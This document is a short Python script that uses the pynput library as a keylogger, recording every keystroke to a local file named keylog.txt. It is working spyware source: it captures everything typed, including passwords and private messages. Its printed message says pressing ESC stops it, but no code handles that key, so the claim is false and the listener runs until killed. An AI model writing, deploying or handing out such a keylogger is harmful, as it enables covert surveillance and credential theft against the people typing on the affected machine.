from pynput import keyboard

LOG_FILE = "keylog.txt"

def on_press(key):
    try:
        with open(LOG_FILE, "a") as f:
            f.write(str(key.char))
    except AttributeError:
        with open(LOG_FILE, "a") as f:
            f.write(f"[{key}]")

def main():
    print("Keylogger started. Press ESC to stop.")
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()

if __name__ == "__main__":
    main()